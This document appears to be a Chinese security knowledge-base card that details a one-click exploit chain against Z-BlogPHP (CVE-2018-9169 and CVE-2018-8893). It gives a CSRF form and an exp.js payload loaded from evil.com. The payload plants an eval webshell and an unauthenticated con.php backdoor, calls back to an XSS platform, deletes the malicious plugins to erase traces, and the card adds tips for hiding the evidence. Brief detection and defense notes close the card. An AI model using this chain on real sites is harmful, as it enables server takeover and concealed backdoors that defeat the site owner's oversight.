---
id: web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain
title: Z-BlogPHP 管理员一次点击的组合链：CSRF 建含 `<script src>` 的插件 → 打开插件管理触发 XSS → 同源 AJAX 用 CVE-2018-8893 建管理员 shell → 借 shell 写免鉴权 con.php → 回调 → 删插件清痕
type: scenario
domain: web
path: web/generic/xss
technique: zblog-csrf-xss-same-origin-ajax-second-getshell-cleanup
tags:
- php
- zblog
- csrf
- stored-xss
- admin-bot
- same-origin
- ajax
- webshell
- second-getshell
- anti-forensics
cve:
- CVE-2018-8893
- CVE-2018-9169
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1464
  verified_at: '2026-12-21T08:46:08+08:00'
  notes: 已对照原文与图 14/15/16/17 核对：图 14 思路图(CSRF→插入XSS→插件管理→触发XSS→Getshell→再次Getshell→回调→清除痕迹→刷新)与卡片一致；图 15 CSRF 表单 app_id 用反斜杠路径的 script src；图 16 exp.js 的 encodeURI+replace(?→%3F)、plugin_edit.php 与 main.php 两次 AJAX、file_put_contents(./AppCentre/con.php) 写免鉴权后门、callback 回调、app_del.php 两次删插件清痕(已补回 id 中 AppCentre 后的 > 字符)、setTimeout reload 均与图一致；con.php 免鉴权访问与默认密码 test 有原文依据。无原文明示受影响版本，未设置。dedup 唯一 duplicate 为卡片自身。未在本地复现。
url: /docs/web/generic/xss/web-generic-xss-zblog-csrf-plugin-script-xss-same-origin-ajax-getshell-cleanup-chain/
draft: false
kb_aliases:
- Z-Blog 组合利用链
- Z-Blog CSRF XSS getshell
- Z-BlogPHP 二次 Getshell
- Z-Blog exp.js
- 同源 AJAX 二次 Getshell
- Z-Blog 后台 XSS 打 shell 链
- CVE-2018-8893 + CVE-2018-9169 组合利用
---

## 一句话结论

Z-BlogPHP 把两个"鸡肋"洞拼成管理员一次点击就 getshell 的链：先用无 Token 的 `plugin_edit.php` 做 CSRF，把带 `<script src=http:\\www.evil.com\exp.js>` 的插件 ID 塞进插件列表（CVE-2018-9169 的注入点）→ 管理员打开插件管理页触发 XSS → exp.js 在目标同源、以管理员会话用 AJAX 把 `app_id` 设为 `AppCentre') || eval($_POST[z]))?>`（CVE-2018-8893）生成只有管理员能用的 main.php 一句话 → 再用该 shell 往可写的 AppCentre 目录写一个免鉴权 `con.php`（`<?php eval($_POST[test]);?>`）→ 加载回调脚本 → 调 `app_del.php` 删掉两个插件清痕并刷新页面。

## 原理

- **两个洞为什么需要组合**：CVE-2018-8893 生成的 `zb_users/plugin/<app_id>/main.php` 开头有 `CheckRights('root')` 管理员检查，裸访问 500（原文：去掉 Cookie 后报无管理员权限）；CVE-2018-9169 是管理员自己写入才触发的 Self-XSS。用 CSRF 让管理员"浏览即写入 + 浏览即 XSS"，XSS 再带管理员会话同源 AJAX —— 两个限制同时消掉。
- **第一步 CSRF 写入 XSS payload**：`plugin_edit.php` 无 CSRF 校验；跨站表单 POST `app_id=AppCentre'><script src=http:\\www.evil.com\exp.js>`、`app_path=main.php`、`app_include=include.php`。原文提示：插件 ID 被当目录名，用 `/` 会与 Linux 路径分隔符冲突导致创建失败，改用 `\`（Windows 下会被转成 `/`）。
- **第二步 XSS 触发**：管理员打开插件管理页（`act=PluginMng`），`plugin.js` 把插件 ID 拼进删除按钮 HTML，注入的 `<script src>` 加载 exp.js（见 [[web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss]]）。
- **第三步 同源 AJAX 二次 Getshell**（exp.js，原文图 16）：在目标源内、携带管理员会话，用 XMLHttpRequest（`getAjaxObj()`：`XMLHttpRequest` 或 `ActiveXObject("Microsoft.XMLHTTP")`）：
  1. `app_id = encodeURI("AppCentre') || eval($_POST[z]))?>").replace("?", "%3F")`；`payload = "app_id=" + app_id + "&app_path=main.php&app_include=include.php"`；POST `./../../zb_users/plugin/AppCentre/plugin_edit.php` → 写入管理员 main.php 一句话（CVE-2018-8893）；
  2. POST `./../../zb_users/plugin/` + app_id + `/main.php`，body 为 `z=file_put_contents('./AppCentre/con.php','<?php eval($_POST[test]);?>');exit();` → 借管理员 shell 写免鉴权后门。写 AppCentre 目录的原因：能生成插件就证明插件管理目录有写权限，其它目录未必有；
  3. 若配置了 `callback`，`document.createElement('script')` 加载 XSS 平台脚本（接收触发反馈/管理员 Cookie 等）；
  4. 清痕：POST `./../../zb_users/plugin/AppCentre/app_del.php?type=plugin&id=AppCentre'><script src=http:\\www.evil.com\exp.js`（删 XSS 插件）与 `...&id=` + app_id（删 shell 插件）；
  5. `setTimeout('location.reload()', 1000)` 刷新页面。
- **最终后门**：原文 exp.js 注释：最后生成木马路径为 `目标URL + ./zb_users/plugin/AppCentre/con.php`，密码 `test`（`<?php eval($_POST[test]);?>`）。

## 触发条件

- 目标 Z-BlogPHP 后台装有 AppCentre 插件，管理员已登录；`plugin_edit.php` 无 CSRF 校验、`plugin.js` 拼接插件 ID 未转义（即 CVE-2018-8893 + CVE-2018-9169 同时存在，原文版本：Z-BlogPHP 1.5.1 Zero 及以下）。
- 管理员访问攻击者的 CSRF 页面后，再打开/停留在「插件管理」页（原文流程：管理员点击恶意链接 → CSRF 插入 XSS → 点击插件管理触发 XSS）。
- 攻击者可托管 exp.js 与回调平台；管理员的浏览器能访问两者。
- 插件目录 `zb_users/plugin/AppCentre/` 对 Web 进程可写。

## 利用步骤

1. 准备 `exp.js`（配置 `pwd` 密码、`callback` 回调地址）与自动提交的 CSRF 表单页面。
2. 诱导管理员打开 CSRF 页面：表单 POST `plugin_edit.php`，`app_id=AppCentre'><script src=http:\\www.evil.com\exp.js>`（用 `\` 代 `/`），`app_path=main.php`，`app_include=include.php`。
3. 管理员点开「插件管理」：`plugin.js` 渲染列表时注入的 `<script src>` 加载 exp.js。
4. exp.js 同源 AJAX：① plugin_edit.php（CVE-2018-8893，写管理员 main.php）→ ② 调 main.php 写 con.php（免鉴权后门）→ ③ 回调 → ④ app_del.php 删两个插件（清痕）→ ⑤ location.reload()。
5. 访问 `目标URL/zb_users/plugin/AppCentre/con.php`，POST `test=...` 得到任意代码执行。
6. 原文提示的改进：CSRF 可改用 iframe 触发以避免提交后页面跳转导致后续不受控；把 app_id 的单引号 payload 换成双引号可让插件管理页的利用痕迹不明显。

## PoC

```html
<!-- CSRF 页面（原文图 15）：管理员访问即创建带 <script src> 的插件 -->
<html><body>
<form action="http://www.evil.com/zblog/zb_users/plugin/AppCentre/plugin_edit.php" method="POST" id="CSRF">
  <input type="hidden" name="app_id" value="AppCentre'><script src=http:\\www.evil.com\exp.js>">
  <input type="hidden" name="app_path" value="main.php">
  <input type="hidden" name="app_include" value="include.php">
</form>
<script>document.getElementById('CSRF').submit();</script>
</body></html>
```

```javascript
// exp.js 关键逻辑（原文图 16 摘要）
var pwd = "test"; var callback = "";
var app_id = encodeURI("AppCentre') || eval($_POST[z]))?>").replace("?", "%3F");
var payload = "app_id=" + app_id + "&app_path=main.php&app_include=include.php";
// 1) CVE-2018-8893：生成管理员 main.php 一句话
xmlhttp.open("POST", "./../../zb_users/plugin/AppCentre/plugin_edit.php", false);
xmlhttp.send(payload);
// 2) 借该 shell 写免鉴权 con.php
xmlhttp2.open("POST", "./../../zb_users/plugin/" + app_id + "/main.php", false);
xmlhttp2.send("z=file_put_contents('./AppCentre/con.php','<?php eval($_POST[" + pwd + "]);?>');exit();");
// 3) 回调加载 XSS 平台脚本（可选）；4) 删两插件清痕；5) 刷新
// xmlhttp3: POST ./../../zb_users/plugin/AppCentre/app_del.php?type=plugin&id=AppCentre'><script src=http:\\www.evil.com\exp.js>
// xmlhttp4: POST ./../../zb_users/plugin/AppCentre/app_del.php?type=plugin&id=<app_id>
setTimeout('location.reload()', 1000);
```

```text
# 最终后门：GET/POST /zb_users/plugin/AppCentre/con.php   test=phpinfo();
```

## 变体与关联

- 链上单点卡：[[web-php-rce-zblog-plugin-edit-appid-regex-nosuffix-mainphp-injection]]（CVE-2018-8893：正则缺 `$` + `<%appid%>` 占位符注入 main.php）、[[web-generic-xss-zblog-plugin-manage-pluginjs-pluginid-single-quote-stored-xss]]（CVE-2018-9169：plugin.js 单引号拼接插件 ID 的 XSS）、[[web-generic-file-upload-zblog-zba-plugin-unpack-xxe-xml-stream-write-webshell]]（CVE-2018-9153：zba 插件包上传写文件）。
- 同类「后台 XSS 借管理员会话 CSRF 写文件/上 shell」：[[web-generic-xss-admin-session-csrf-file-upload-edit-rce]]（同源 fetch 读静态 token + 上传/改 index.php 的通用形态）。
- 变体：XSS 用 `<svg onload>` 内联 payload（见 CVE-2018-9169 卡）；CSRF 用 iframe 避免跳转；用 `<script src>` 外链脚本承载完整 exp.js（原文做法）。

## 检测与防御

- 检测：`plugin_edit.php` 的 `app_id` 含 `'`、`<`、`>`、`|`、`?` 等字符或目录名含尖括号；插件管理页出现含 `<script`/`<svg` 的插件名；`app_del.php` 被管理员会话中的 XHR 频繁调用；`zb_users/plugin/AppCentre/con.php` 等新出现的 PHP 文件；Web 日志中 Referer 为插件管理页、目标为 plugin_edit.php 的 XHR 请求。
- 防御：`plugin_edit.php` 加 CSRF Token、`app_id` 改 `^[A-Za-z0-9_]{3,30}$` 全串校验；`plugin.js` 输出插件 ID 前转义或用 DOM text；插件管理/上传等后台接口统一 CSRF Token；升级修复版本（原文：官方 2018-03-29 修复，链因此断开）。
